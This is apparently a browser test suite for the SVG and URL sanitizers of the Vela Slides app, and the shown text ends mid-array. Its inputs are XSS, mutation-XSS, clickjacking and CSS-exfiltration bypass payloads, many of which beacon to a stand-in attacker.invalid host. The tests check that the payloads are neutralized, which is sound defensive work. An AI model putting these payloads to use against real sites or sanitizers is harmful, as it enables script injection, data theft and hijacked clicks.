// © 2025-present Rui Quintino. Vela Slides — licensed under ELv2. See LICENSE.
// ── Security: SVG sanitizer bypass regression (v12.44) ───────────────
// The svg block previously used a regex chain that let unquoted and
// whitespace-obfuscated javascript: URIs through. These assert the
// DOM-based sanitizeSvgMarkup() neutralizes the known bypasses.
uiSuite("SVG Sanitizer (XSS)", [
  { name: "Benign svg survives sanitization", fn: async () => {
    const out = sanitizeSvgMarkup("<rect x='1' y='1' width='8' height='8' fill='#3b82f6'/>");
    return out.includes("<rect") && out.includes("#3b82f6");
  }},
  { name: "Unquoted javascript: href stripped (or whole svg rejected)", fn: async () => {
    const out = sanitizeSvgMarkup('<a href=javascript:alert(1)><text>x</text></a>');
    return !/javascript:/i.test(out);
  }},
  { name: "Quoted javascript: href stripped", fn: async () => {
    const out = sanitizeSvgMarkup('<a href="javascript:alert(1)"><text>x</text></a>');
    return !/javascript:/i.test(out) && !/href\s*=/i.test(out.replace(/data-blocked-href/gi, ""));
  }},
  { name: "Whitespace-obfuscated scheme neutralized", fn: async () => {
    const out = sanitizeSvgMarkup('<a href="java\tscript:alert(1)"><text>x</text></a>');
    // either attr removed, or whitespace normalized so it is no longer a javascript scheme
    return !/javascript:/i.test(out.replace(/\s+/g, ""));
  }},
  { name: "xlink:href javascript: stripped", fn: async () => {
    const out = sanitizeSvgMarkup('<a xlink:href="javascript:alert(1)"><text>x</text></a>');
    return !/javascript:/i.test(out);
  }},
  { name: "data: URI in href stripped", fn: async () => {
    const out = sanitizeSvgMarkup('<image href="data:text/html,<script>alert(1)</script>" />');
    return !/data:/i.test(out);
  }},
  { name: "Event handler attribute stripped", fn: async () => {
    const out = sanitizeSvgMarkup('<rect width="10" height="10" onload="alert(1)" />');
    return !/\bon\w+\s*=/i.test(out);
  }},
  { name: "Event handler on <style> stripped (bare)", fn: async () => {
    // <style> is a common SVG/HTML element: a surviving on* handler goes live on
    // the HTML re-parse. Must be stripped like any other element's handler.
    const out = sanitizeSvgMarkup('<style onload="alert(1)">.a{fill:#000}</style><rect/>');
    return !/\bon\w+\s*=/i.test(out);
  }},
  { name: "Event handler on <style> nested in <desc>/<title> stripped (mXSS)", fn: async () => {
    // desc/title are HTML integration points — the classic namespace-confusion
    // mutation-XSS setup. Neither the nested handler nor a top-level one survives.
    const a = sanitizeSvgMarkup('<desc><style onload="alert(1)">x</style></desc><rect/>');
    const b = sanitizeSvgMarkup('<title><style onload="alert(1)">x</style></title><rect/>');
    return !/\bon\w+\s*=/i.test(a) && !/\bon\w+\s*=/i.test(b);
  }},
  { name: "SVG output has no handler after HTML re-parse (mXSS backstop)", fn: async () => {
    // Independent output-side check: whatever survives must be inert when the
    // sink re-parses it as HTML — no element carries an on* handler.
    const out = sanitizeSvgMarkup('<desc><style onload="alert(1)">x</style></desc><g onclick="alert(2)"><rect/></g>');
    const html = new DOMParser().parseFromString(`<div>${out}</div>`, "text/html");
    return ![...html.querySelectorAll("*")].some((el) => [...el.attributes].some((at) => /^on/i.test(at.name)));
  }},
  { name: "script element stripped", fn: async () => {
    const out = sanitizeSvgMarkup('<g><script>alert(1)</script></g>');
    return !/<script/i.test(out);
  }},
  { name: "foreignObject element stripped", fn: async () => {
    const out = sanitizeSvgMarkup('<foreignObject><img src=x onerror=alert(1)></foreignObject>');
    return !/<foreignobject/i.test(out) && !/onerror/i.test(out);
  }},
  // CSS-text exfil: <style>/<link> inside SVG fire an outbound GET via url() /
  // @import / rel=stylesheet with no CSP backstop. We filter <style> textContent
  // (preserve legitimate class-based styling and url(#fragment) refs that
  // Mermaid/Vera diagrams need), and block <link> outright.
  { name: "SVG <style> with external url() removed (exfil blocked)", fn: async () => {
    const out = sanitizeSvgMarkup('<style>* { background: url("https://attacker.invalid/?d=x") }</style><rect/>');
    return !/attacker\.invalid/i.test(out) && !/<style[\s>]/i.test(out);
  }},
  { name: "SVG <style> @import removed (exfil blocked)", fn: async () => {
    const out = sanitizeSvgMarkup('<style>@import url("https://attacker.invalid/x.css");</style><rect/>');
    return !/attacker\.invalid/i.test(out) && !/@import/i.test(out) && !/<style[\s>]/i.test(out);
  }},
  { name: "SVG <style> with CSS \\XX escape removed (escape-bypass blocked)", fn: async () => {
    // \75rl(...) decodes to url(...) in the CSS parser — escape-token bypass
    const out = sanitizeSvgMarkup('<style>* { background: \\75rl("https://attacker.invalid/") }</style><rect/>');
    return !/attacker\.invalid/i.test(out) && !/<style[\s>]/i.test(out);
  }},
  { name: "SVG <style> element stripped (document-global CSS disallowed; shapes still render)", fn: async () => {
    // A <style> is document-global (not SVG-scoped) — dropped outright, not filtered.
    // The shape element survives so geometry still renders; only the class CSS is gone.
    const out = sanitizeSvgMarkup('<style>.node{fill:#3b82f6;stroke:#888}.edge{stroke-width:2}</style><rect class="node"/>');
    return !/<style[\s>]/i.test(out) && !/#3b82f6/.test(out) && /<rect/i.test(out);
  }},
  { name: "SVG url(#fragment) paint refs preserved via presentation attrs (<style> dropped)", fn: async () => {
    // Paint-server refs belong on presentation attributes, which remain allowed+validated.
    const out = sanitizeSvgMarkup('<rect fill="url(#grad1)" marker-end="url(#mark)" clip-path="url(#c)"/>');
    return /fill="url\(#grad1\)"/.test(out) && /marker-end="url\(#mark\)"/.test(out) && /clip-path="url\(#c\)"/.test(out);
  }},
  // v12.59 — string-source CSS image functions (no url() token) auto-fetch on
  // render. image-set/image/cross-fade/src were the residual bypass of the
  // v12.53 url()-only filter. Vela decks load NOTHING external.
  { name: "SVG <style> image-set() string source removed (beacon blocked)", fn: async () => {
    const out = sanitizeSvgMarkup('<style>[x^="V"]{background:image-set("https://attacker.invalid/b?p=V" 1x)}</style><rect/>');
    return !/attacker\.invalid/i.test(out) && !/<style[\s>]/i.test(out);
  }},
  { name: "SVG <style> -webkit-image-set / cross-fade / src() removed", fn: async () => {
    const out = sanitizeSvgMarkup('<style>a{background:-webkit-image-set("https://attacker.invalid/x" 1x)}b{x:cross-fade(url(#a),"https://attacker.invalid/y",50%)}c{x:src("https://attacker.invalid/z")}</style><rect/>');
    return !/attacker\.invalid/i.test(out) && !/<style[\s>]/i.test(out);
  }},
  { name: "SVG fill='url(https://…)' presentation attr removed", fn: async () => {
    const out = sanitizeSvgMarkup('<rect fill="url(https://attacker.invalid/b)" filter="url(https://attacker.invalid/f)"/>');
    return !/attacker\.invalid/i.test(out);
  }},
  // v13.18 — detection must not depend on a closing ')': the CSS tokenizer consumes
  // an UNTERMINATED url( to end-of-input and still emits a fetchable url-token, so a
  // paren-balanced regex missed both the bare and quoted unterminated forms.
  { name: "SVG <style> unterminated url( (bare) removed (EOF url-token)", fn: async () => {
    const out = sanitizeSvgMarkup('<style>rect{fill:url(https://attacker.invalid/b?d=x</style><rect/>');
    return !/attacker\.invalid/i.test(out) && !/<style[\s>]/i.test(out);
  }},
  { name: "SVG <style> unterminated url( (quoted) removed (EOF url-token)", fn: async () => {
    const out = sanitizeSvgMarkup('<style>rect{fill:url("https://attacker.invalid/b?d=x</style><rect/>');
    return !/attacker\.invalid/i.test(out) && !/<style[\s>]/i.test(out);
  }},
  { name: "SVG style='…url(https://…' unterminated attr removed", fn: async () => {
    const out = sanitizeSvgMarkup('<rect style="background-image:url(https://attacker.invalid/b" mask="url(https://attacker.invalid/m"/>');
    return !/attacker\.invalid/i.test(out);
  }},
  { name: "SVG scheme-relative url(//host) removed", fn: async () => {
    const out = sanitizeSvgMarkup('<style>*{background:url(//attacker.invalid/b)}</style><rect fill="url(//attacker.invalid/p)"/>');
    return !/attacker\.invalid/i.test(out) && !/<style[\s>]/i.test(out);
  }},
  { name: "SVG <style> @font-face char-exfil removed", fn: async () => {
    const out = sanitizeSvgMarkup('<style>@font-face{font-family:x;src:url(https://attacker.invalid/f)}text{font-family:x}</style><text x="1" y="9">A</text>');
    return !/attacker\.invalid/i.test(out) && !/@font-face/i.test(out) && !/<style[\s>]/i.test(out);
  }},
  { name: "SVG url(#fragment) whitespace on presentation attr preserved (no false reject)", fn: async () => {
    // isSvgStyleSafe still guards url-ref presentation attrs; url( #frag ) must not false-reject.
    const out = sanitizeSvgMarkup('<rect fill="url( #grad )" clip-path="url(#c)"/>');
    return /#grad/.test(out) && /url\(#c\)/.test(out);
  }},
  // v13.46 — CSS custom-property indirection. A lexical value filter inspects the
  // DECLARED text; a custom property is an untyped token bag substituted at
  // computed-value time, i.e. after those checks have run, so an indirected value
  // can re-assemble a fetching primitive the filter never saw. Custom properties
  // also inherit, so the store and the load can sit on different elements.
  { name: "SVG custom-property indirection into an image source removed", fn: async () => {
    const out = sanitizeSvgMarkup('<rect style=\'--p:"https:attacker.invalid/b";background-image:image-set(var(--p) 1x)\'/>');
    return !/attacker\.invalid/i.test(out) && !/var\s*\(/i.test(out) && !/--p/.test(out);
  }},
  { name: "SVG custom property inherited across elements (store on <g>, load on child) removed", fn: async () => {
    const out = sanitizeSvgMarkup('<g style=\'--p:"https:attacker.invalid/b"\'><rect style="mask-image:image-set(var(--p) 1x)"/></g>');
    return !/attacker\.invalid/i.test(out) && !/var\s*\(/i.test(out);
  }},
  { name: "SVG attr()/env() indirection removed (whole substitution family)", fn: async () => {
    // attr() reads a DOM attribute the sanitizer preserves verbatim, so the URL
    // never appears in the CSS text; env() binds at the same late stage as var().
    const a = sanitizeSvgMarkup('<rect data-u="https://attacker.invalid/b" style="fill:attr(data-u url)"/>');
    const b = sanitizeSvgMarkup('<rect data-u="url(https://attacker.invalid/b)" fill="attr(data-u)"/>');
    const c = sanitizeSvgMarkup('<rect style="background-image:image-set(env(x) 1x)"/>');
    return !/attr\s*\(|env\s*\(/i.test(a + b + c) && !/\sstyle=/i.test(a) && !/\sfill=/i.test(b);
  }},
  { name: "SVG transform allowlisted in inline style (parity with the transform attribute)", fn: async () => {
    // The transform ATTRIBUTE was never gated, so rejecting only the CSS spelling
    // removed real exported-diagram layout without removing any capability.
    const out = sanitizeSvgMarkup('<g style="transform:translate(10px,10px)"><rect width="10" height="10" fill="red"/></g>');
    return /transform:translate\(10px,10px\)/.test(out) && /fill="red"/.test(out);
  }},
  { name: "SECURITY: neither transform spelling escapes the clipped render sink", fn: async () => {
    // The UI-integrity invariant that makes the line above safe: transform cannot
    // leave an overflow:hidden ancestor (position, which can, stays rejected).
    const host = document.createElement("div");
    host.style.cssText = "width:120px;height:80px;overflow:hidden;position:relative";
    document.body.appendChild(host);
    try {
      host.innerHTML = sanitizeSvgMarkup(
        '<g style="transform:translate(-900px,-900px) scale(60)" transform="translate(-900,-900) scale(60)">' +
        '<rect width="20" height="20" fill="red"/></g>');
      const hb = host.getBoundingClientRect();
      // Hit-test, not bounding rects: SVG clips paint, so a rect over-reports.
      const probes = [[hb.right + 40, hb.bottom + 40], [Math.floor(innerWidth / 2), Math.floor(innerHeight / 2)]];
      const escaped = probes.some(([x, y]) => {
        const el = document.elementFromPoint(x, y);
        return !!(el && host.contains(el));
      });
      const noPositioning = !/position\s*:/i.test(host.innerHTML);
      const rendered = /fill="red"/.test(host.innerHTML);
      return !escaped && noPositioning && rendered;
    } finally { host.remove(); }
  }},
  { name: "SECURITY: deck SVG cannot un-clip its own viewport to cover sibling content", fn: async () => {
    // overflow on an <svg> overrides the UA viewport clip, so a negative-geometry
    // child paints and hit-tests outside the deck's box. Prove it against a real
    // sibling: the escaped rect must not become the element at the sibling's point.
    const sib = document.createElement("div");
    sib.style.cssText = "width:200px;height:60px;background:#ddd";
    const host = document.createElement("div");
    host.style.cssText = "width:60px;height:60px";
    document.body.appendChild(sib); document.body.appendChild(host);
    try {
      host.innerHTML = sanitizeSvgMarkup(
        '<svg xmlns="http://www.w3.org/2000/svg" width="60" height="60" overflow="visible" style="overflow:visible">' +
        '<rect x="-300" y="-300" width="900" height="900" fill="red"/></svg>');
      const r = sib.getBoundingClientRect();
      const hit = document.elementFromPoint(Math.floor(r.left + r.width / 2), Math.floor(r.top + r.height / 2));
      const covered = !!(hit && host.contains(hit));
      const rendered = /<rect/i.test(host.innerHTML);
      return !covered && !/overflow/i.test(host.innerHTML) && rendered;
    } finally { sib.remove(); host.remove(); }
  }},
  { name: "SECURITY: deck SVG cannot become an invisible click interceptor over sibling content", fn: async () => {
    // transform on the BOUNDARY <svg> relocates the box and its hit-testing while
    // painting nothing — deck content silently takes clicks meant for a neighbour.
    // Victim is static and precedes the host so it cannot out-rank the attacker in
    // paint order (a positioned victim would mask a real escape).
    const victim = document.createElement("div");
    victim.style.cssText = "width:300px;height:60px;background:#dde";
    const host = document.createElement("div");
    host.style.cssText = "width:240px;height:90px";
    document.body.appendChild(victim); document.body.appendChild(host);
    try {
      host.innerHTML = sanitizeSvgMarkup(
        '<svg xmlns="http://www.w3.org/2000/svg" width="240" height="90" transform="scale(20)" style="transform:scale(20)">' +
        '<rect width="240" height="90" fill="none" pointer-events="all"/></svg>');
      const r = victim.getBoundingClientRect();
      const hit = document.elementFromPoint(Math.floor(r.left + r.width / 2), Math.floor(r.top + r.height / 2));
      const intercepts = !!(hit && host.contains(hit));
      const clean = !/transform|pointer-events/i.test(host.innerHTML);
      const rendered = /<rect/i.test(host.innerHTML);
      return !intercepts && clean && rendered;
    } finally { victim.remove(); host.remove(); }
  }},
  { name: "SVG inner transform/filter preserved (diagram layout still works)", fn: async () => {
    const out = sanitizeSvgMarkup('<g transform="translate(5,5)" filter="url(#f)" style="transform-origin:0 0"><rect width="9" height="9" style="filter:blur(2px)"/></g>');
    return /transform="translate\(5,5\)"/.test(out) && /filter="url\(#f\)"/.test(out) &&
           /transform-origin:0 0/.test(out) && /filter:blur\(2px\)/.test(out);
  }},
  { name: "SVG marker overflow=visible preserved (arrowhead idiom)", fn: async () => {
    const out = sanitizeSvgMarkup('<defs><marker id="a" overflow="visible" markerWidth="4" markerHeight="4"><path d="M0,-5L10,0L0,5"/></marker></defs><line x1="0" y1="0" x2="9" y2="9" marker-end="url(#a)"/>');
    return /overflow="visible"/.test(out) && /url\(#a\)/.test(out);
  }},
  { name: "SVG slashless authority (scheme without //) removed", fn: async () => {
    const out = sanitizeSvgMarkup('<rect style="background-image:url(https:attacker.invalid/b)" fill="url(https:attacker.invalid/p)"/>');
    return !/attacker\.invalid/i.test(out);
  }},
  { name: "SVG inline-style property allowlist drops image-loading/overlay properties", fn: async () => {
    const out = sanitizeSvgMarkup('<rect fill="red" style="background-image:url(#a);cursor:url(#c),auto;transform:scale(500)"/>');
    return !/style=/i.test(out) && /fill="red"/.test(out);
  }},
  { name: "SVG legitimate paint/text inline style preserved (no false reject)", fn: async () => {
    const out = sanitizeSvgMarkup('<text style="fill:#3b82f6;font-family:Inter,sans-serif;text-anchor:middle;opacity:0.8;text-transform:uppercase;cursor:pointer">A</text>');
    return /fill:#3b82f6/.test(out) && /text-anchor:middle/.test(out) &&
           /text-transform:uppercase/.test(out) && /cursor:pointer/.test(out);
  }},
  { name: "SVG double-hyphen fragment ids preserved (custom-property reject is declaration-anchored)", fn: async () => {
    // `--` inside url(#id) is ordinary id naming, not a custom property: a store
    // can only be introduced at the start of a declaration.
    const out = sanitizeSvgMarkup('<rect fill="url(#grad--blue)" clip-path="url(#clip--1)" style="stroke:url(#s--2)"/>');
    return /url\(#grad--blue\)/.test(out) && /url\(#clip--1\)/.test(out) && /url\(#s--2\)/.test(out);
  }},
  { name: "SECURITY: browser-truth — indirected deck SVG CSS makes no outbound request", fn: async () => {
    // Real-sink proof: render the sanitizer's OUTPUT the way the app does and watch
    // the browser's own resource timeline. A source-level "the regex rejects it" is
    // not evidence that nothing fetched; a PerformanceObserver entry is.
    const host = document.createElement("div");
    document.body.appendChild(host);
    const seen = [];
    const obs = new PerformanceObserver((l) => { for (const e of l.getEntries()) seen.push(e.name); });
    try {
      obs.observe({ entryTypes: ["resource"] });
      host.innerHTML = sanitizeSvgMarkup(
        '<svg xmlns="http://www.w3.org/2000/svg" style=\'--p:"https:attacker.invalid/b1";background-image:image-set(var(--p) 1x)\'>' +
        '<rect style=\'--q:"https:attacker.invalid/b2";mask-image:image-set(var(--q) 1x)\'/></svg>');
      // Poll rather than sleep a fixed window: a failed request to an unresolvable
      // host lands as a resource entry at an unpredictable delay, and a window too
      // short lets the observer see nothing — which would silently reduce this to
      // the string check below and stop it detecting a regression. Bail out early
      // the moment an entry appears (the failing direction needs no waiting).
      for (let i = 0; i < 30 && !seen.length; i++) await new Promise((r) => setTimeout(r, 100));
      for (const e of obs.takeRecords()) seen.push(e.name);
      return !seen.some((u) => /attacker\.invalid/i.test(u)) && !/attacker\.invalid/i.test(host.innerHTML);
    } finally { obs.disconnect(); host.remove(); }
  }},
  { name: "SECURITY: deck SVG <style> cannot restyle/relocate app chrome (S16/S17 redress+clickjack)", fn: async () => {
    // The load-bearing regression test for the UI-integrity family: render a
    // hostile deck SVG the SAME way the app does (sanitize -> innerHTML) and prove
    // deck CSS cannot reach a real app control (no restyle, no reposition, no hide).
    const victim = document.createElement("button");
    victim.setAttribute("title", "Delete slide (Del)");
    victim.style.background = "rgb(1, 2, 3)";
    document.body.appendChild(victim);
    const host = document.createElement("div");
    document.body.appendChild(host);
    try {
      const payload = '<style>button[title^="Delete slide"]{position:fixed !important;background:rgb(34,197,94) !important;opacity:0 !important}*{color:red !important}</style><rect width="10" height="10"/>';
      host.innerHTML = sanitizeSvgMarkup(payload);
      const noStyle = !host.querySelector("style") && !/<style[\s>]/i.test(host.innerHTML);
      const cs = getComputedStyle(victim);
      const bg = (cs.backgroundColor || "").replace(/\s/g, "");
      const unaffected = bg === "rgb(1,2,3)" && cs.position !== "fixed" && cs.opacity === "1";
      return noStyle && unaffected;
    } finally { host.remove(); victim.remove(); }
  }},
  { name: "SECURITY: deck SVG inline style cannot overlay app chrome (fixed-position clickjack)", fn: async () => {
    // R4A vector: the <style> ELEMENT was removed, but an inline style="" on an SVG
    // element carrying position:fixed/inset/z-index/viewport-sizing escapes the
    // non-clipped study-notes/teacher diagram sinks and overlays whole-app chrome.
    // Prove the real sanitizer output produces no viewport-covering fixed/absolute element.
    const host = document.createElement("div");
    document.body.appendChild(host);
    try {
      const payload = '<rect fill="red" style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:2147483647;pointer-events:auto"/><g style="position:fixed;inset:0;z-index:99999"><rect width="50" height="50"/></g>';
      host.innerHTML = sanitizeSvgMarkup(payload);
      const overlay = Array.from(host.querySelectorAll("*")).some((el) => {
        const p = getComputedStyle(el).position;
        return p === "fixed" || p === "absolute";
      });
      const mid = document.elementFromPoint(Math.floor(innerWidth / 2), Math.floor(innerHeight / 2));
      const covered = !!(mid && host.contains(mid));
      const clean = !/position\s*:/i.test(host.innerHTML) && !/z-index/i.test(host.innerHTML) && /fill="red"/.test(host.innerHTML);
      return !overlay && !covered && clean;
    } finally { host.remove(); }
  }},
  { name: "SVG external <image href> beacon removed (#fragment only)", fn: async () => {
    const out = sanitizeSvgMarkup('<image href="https://attacker.invalid/b.png"/>');
    return !/attacker\.invalid/i.test(out);
  }},
  { name: "SVG <feImage href> external removed (Roundcube class)", fn: async () => {
    const out = sanitizeSvgMarkup('<filter><feImage href="https://attacker.invalid/b.png"/><feImage xlink:href="https://attacker.invalid/c.png"/></filter>');
    return !/attacker\.invalid/i.test(out);
  }},
  { name: "SVG #fragment paint refs + <a> https click-link preserved (v12.59)", fn: async () => {
    const refs = sanitizeSvgMarkup('<rect fill="url(#grad)" clip-path="url(#c)"/>');
    const link = sanitizeSvgMarkup('<a href="https://example.com/x"><text>hi</text></a>');
    return /url\(#grad\)/.test(refs) && /url\(#c\)/.test(refs) && /href="https:\/\/example\.com\/x"/.test(link);
  }},
  { name: "SVG <link rel=stylesheet> stripped outright", fn: async () => {
    const out = sanitizeSvgMarkup('<link rel="stylesheet" href="https://attacker.invalid/x.css"/><rect/>');
    return !/<link/i.test(out) && !/attacker\.invalid/i.test(out);
  }},
  // Mutation-XSS round-trip: sanitize, then re-parse as HTML exactly like
  // dangerouslySetInnerHTML does, and assert no live event handler materializes.
  { name: "CDATA-in-style mXSS round-trip neutralized", fn: async () => {
    const out = sanitizeSvgMarkup("<style><![CDATA[</style><img src=x onerror=alert(1)>]]" + "></style>");
    const d = document.createElement("div"); d.innerHTML = out;
    return !_$$("*", d).some((el) => Array.from(el.attributes || []).some((a) => /^on/i.test(a.name)));
  }},
  { name: "CDATA-in-text mXSS round-trip neutralized", fn: async () => {
    const out = sanitizeSvgMarkup("<text><![CDATA[</text><img src=x onerror=alert(1)>]]" + "></text>");
    const d = document.createElement("div"); d.innerHTML = out;
    return !_$$("*", d).some((el) => Array.from(el.attributes || []).some((a) => /^on/i.test(a.name)));
  }},
  { name: "Comment-node smuggling neutralized", fn: async () => {
    const out = sanitizeSvgMarkup("<!--<img src=x onerror=alert(1)>-->");
    const d = document.createElement("div"); d.innerHTML = out;
    return !d.querySelector("img") && !/onerror/i.test(out);
  }},
  { name: "sanitizeUrl blocks javascript:/data:/vbscript:", fn: async () => {
    return sanitizeUrl("javascript:alert(1)") === "" &&
           sanitizeUrl("data:text/html,<script>alert(1)</script>") === "" &&
           sanitizeUrl("vbscript:msgbox(1)") === "" &&
           sanitizeUrl("https://example.com/x") === "https://example.com/x";
  }},
  { name: "sanitizeUrl rejects UNC/backslash/protocol-relative refs (parse-vs-emit)", fn: async () => {
    // A schemeless authority ref parses as http(s) (passing the allowlist) but
    // must not survive raw into an export hyperlink target — it is rejected, not
    // emitted verbatim. http(s) links come back in canonical form.
    return sanitizeUrl("\\\\host\\share\\x") === "" &&
           sanitizeUrl("//host.example/x") === "" &&
           sanitizeUrl("/\\host/x") === "" &&
           sanitizeUrl("http:\\\\host\\x") === "" &&
           sanitizeUrl("https:/host.example") === "" &&
           sanitizeUrl("https://host.example/a") === "https://host.example/a" &&
           sanitizeUrl("data:image/png;base64,AAAA", ["data:"]) === "data:image/png;base64,AAAA";
  }},
  { name: "item-level links sanitized by sanitizeBlock", fn: async () => {
    const ir = sanitizeBlock({ type: "icon-row", items: [{ text: "x", link: "javascript:alert(1)" }] });
    const fl = sanitizeBlock({ type: "flow", items: [{ label: "n", link: "javascript:alert(1)" }] });
    return !ir.items[0].link && !fl.items[0].link;
  }},
  { name: "SMIL animate/animateTransform/animateMotion stripped", fn: async () => {
    const a = sanitizeSvgMarkup('<a><animate attributeName="href" to="javascript:alert(1)" begin="0s"/><text>x</text></a>');
    const t = sanitizeSvgMarkup('<rect><animateTransform attributeName="transform" type="rotate" onbegin="alert(1)"/></rect>');
    const mo = sanitizeSvgMarkup('<rect><animateMotion onbegin="alert(1)" dur="1s"/></rect>');
    return !/<animate/i.test(a) && !/<animatetransform/i.test(t) && !/<animatemotion/i.test(mo) && !/onbegin/i.test(t + mo);
  }},
  // Entity-encoded scheme: parser decodes &#58;/&#x3a;/&#115; before the scheme check runs
  { name: "Entity-encoded javascript: scheme stripped (dec/hex/letter)", fn: async () => {
    const hasJsAnchor = (mk) => { const d = document.createElement("div"); d.innerHTML = sanitizeSvgMarkup(mk);
      return _$$("a", d).some((a) => /^\s*javascript:/i.test((a.getAttribute("href") || "").replace(/\s/g, ""))); };
    return !hasJsAnchor('<a href="javascript&#58;alert(1)"><text>x</text></a>') &&
           !hasJsAnchor('<a href="javascript&#x3a;alert(1)"><text>x</text></a>') &&
           !hasJsAnchor('<a href="java&#115;cript:alert(1)"><text>x</text></a>');
  }},
  // Regex-class bypasses: tag reconstruction + unclosed/incomplete tags → fail-closed empty output
  { name: "Tag-reconstruction <scr<script>..ipt> neutralized", fn: async () => {
    const out = sanitizeSvgMarkup("<scr<script></script>ipt>alert(1)</scr<script></script>ipt>");
    const d = document.createElement("div"); d.innerHTML = out;
    return !/<script/i.test(out) && !d.querySelector("script");
  }},
  // sanitizeString: single-pass /<[^>]*>/ is incomplete (an unclosed "<script" has
  // no ">" to match, and reconstruction can rejoin fragments). Fixpoint loop +
  // residual "<" strip must leave no live tag opener, while bare "<" math survives.
  { name: "sanitizeString neutralizes unclosed/reconstructed tags", fn: async () => {
    const bad = ["<script", "<scr<script>ipt>alert(1)", "<img src=x onerror=alert(1)", "<<script>>alert"];
    const clean = bad.every((s) => { const o = sanitizeString(s); return !/<script/i.test(o) && !/<[a-z!/]/i.test(o); });
    return clean && sanitizeString("a < b") === "a < b";
  }},
  { name: "Unclosed iframe/embed/script/foreignObject neutralized", fn: async () => {
    const danger = (mk) => { const out = sanitizeSvgMarkup(mk); const d = document.createElement("div"); d.innerHTML = out;
      return !!d.querySelector("iframe,embed,script,foreignObject") ||
             _$$("*", d).some((el) => Array.from(el.attributes || []).some((a) => /^on/i.test(a.name))); };
    return !danger('<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">') &&
           !danger('<embed src="data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;">') &&
           !danger("<script>alert(1)") &&
           !danger("<foreignObject><img src=x onerror=alert(1)>");
  }},
  { name: "vbscript: via xlink:href stripped", fn: async () => {
    const out = sanitizeSvgMarkup('<svg xmlns:xlink="http://www.w3.org/1999/xlink"><a xlink:href="vbscript:msgbox(1)"><text>x</text></a></svg>');
    return !/vbscript:/i.test(out);
  }},
  // Mixed-case schemes — DOMParser preserves case in attribute values; the sanitizer
  // must fold case before scheme comparison.
  { name: "Mixed-case javascript:/data:/vbscript: schemes stripped", fn: async () => {
    const hasJsAnchor = (mk) => { const d = document.createElement("div"); d.innerHTML = sanitizeSvgMarkup(mk);
      return _$$("a,image", d).some((el) => {
        const v = (el.getAttribute("href") || el.getAttribute("xlink:href") || "").replace(/[\u0000-\u0020]/g, "").toLowerCase();
        return v.startsWith("javascript:") || v.startsWith("data:") || v.startsWith("vbscript:"); }); };
    return !hasJsAnchor('<a href="JaVaScRiPt:alert(1)"><text>x</text></a>') &&
           !hasJsAnchor('<a href="JAVASCRIPT:alert(1)"><text>x</text></a>') &&
           !hasJsAnchor('<a href="Data:text/html,<script>alert(1)</script>"><text>x</text></a>') &&
           !hasJsAnchor('<a xlink:href="VbScript:msgbox(1)"><text>x</text></a>');
  }},
  // Allowlist enforcement — unexpected protocols (file:, blob:, chrome:, intent:) must be
  // stripped after browser normalization, not just the historic js:/data:/vbscript: trio.
  { name: "Unexpected protocols (file:/blob:/chrome:/intent:) stripped from href", fn: async () => {
    const has = (mk, scheme) => { const d = document.createElement("div"); d.innerHTML = sanitizeSvgMarkup(mk);
      return _$$("a", d).some((el) => (el.getAttribute("href") || "").toLowerCase().startsWith(scheme)); };
    return !has('<a href="file:///etc/passwd"><text>x</text></a>', "file:") &&
           !has('<a href="blob:https://x/abc"><text>x</text></a>', "blob:") &&
           !has('<a href="chrome://settings"><text>x</text></a>', "chrome:") &&
           !has('<a href="intent://x"><text>x</text></a>', "intent:");
  }},
  // The link forms the canonical gate (sanitizeUrl) admits, plus a same-document
  // fragment, must SURVIVE (regression guard). v13.95: the SVG anchor uses that
  // one gate, so a form it rejects for block.link (no explicit scheme, tel:) is
  // dropped here too — see the next test.
  { name: "Allowlisted href forms preserved (http/https/mailto/#frag)", fn: async () => {
    const keptHref = (mk) => { const d = document.createElement("div"); d.innerHTML = sanitizeSvgMarkup(mk);
      const a = d.querySelector("a"); return a && a.getAttribute("href"); };
    return !!keptHref('<a href="https://example.com/x"><text>x</text></a>') &&
           !!keptHref('<a href="http://example.com/x"><text>x</text></a>') &&
           !!keptHref('<a href="mailto:a@b.c"><text>x</text></a>') &&
           !!keptHref('<a href="#anchor"><text>x</text></a>');
  }},
  // v13.95 — the attribute pass decides on namespace + local name, by allowlist.
  // These run in the real browser parser and serializer (the Node suite in
  // tests/test_svg_mxss.cjs covers the same invariant under jsdom).
  { name: "SVG anchor href agrees with the canonical link gate; navigation attributes are constants", fn: async () => {
    const anchor = (mk) => new DOMParser().parseFromString(sanitizeSvgMarkup(mk), "image/svg+xml").querySelector("a");
    const forms = ["https://example.com/a", "http://example.com", "mailto:a@b.c", "//example.com/x", "/\\example.com", "https:example.com", "path/to/x.svg", "tel:+15551234", "ftp://example.com/"];
    const agree = forms.every((v) => { const a = anchor(`<a href="${v}"><text>x</text></a>`); return a && a.getAttribute("href") === (sanitizeUrl(v) || null); });
    const nav = anchor('<a href="https://example.com/" ping="https://example.com/p" target="_top" download="x" rel="opener" referrerpolicy="unsafe-url" type="text/html"><text>x</text></a>');
    // A deck target / rel never survives. An external link gets the two constant
    // values (a click opens a new tab, not the app page); other links get none.
    const sig = (a) => !!a && Array.from(a.attributes).map((x) => `${x.name}=${x.value}`).join(" ");
    const frag = anchor('<a href="#local" target="_blank" rel="noopener noreferrer"><text>x</text></a>');
    const none = anchor('<a target="_blank" rel="noopener noreferrer"><text>x</text></a>');
    return agree && sig(nav) === "href=https://example.com/ target=_blank rel=noopener noreferrer" &&
           sig(frag) === "href=#local" && sig(none) === "";
  }},
  { name: "SVG conditional attributes kept: <switch> shows the same branch", fn: async () => {
    const d = document.createElement("div");
    d.style.cssText = "position:fixed;left:-9999px;top:0";
    d.innerHTML = sanitizeSvgMarkup('<svg xmlns="http://www.w3.org/2000/svg" width="40" height="40"><switch><rect id="sw-a" requiredExtensions="urn:example:not-supported" width="10" height="10"/><rect id="sw-b" width="20" height="20"/></switch></svg>');
    document.body.appendChild(d);
    try {
      const a = d.querySelector("#sw-a"), b = d.querySelector("#sw-b");
      return !!a && !!b && a.getAttribute("requiredExtensions") === "urn:example:not-supported" &&
             a.getBoundingClientRect().width === 0 && b.getBoundingClientRect().width === 20;
    } finally { d.remove(); }
  }},
  { name: "SVG aliased XLink prefix: second sanitizer pass changes nothing", fn: async () => {
    const X = "http://www.w3.org/1999/xlink", S = "http://www.w3.org/2000/svg";
    return [
      `<svg xmlns="${S}"><defs><path id="p" d="M0 0h9"/></defs><text><textPath startOffset="1" xmlns:q="${X}" q:href="#p">t</textPath></text></svg>`,
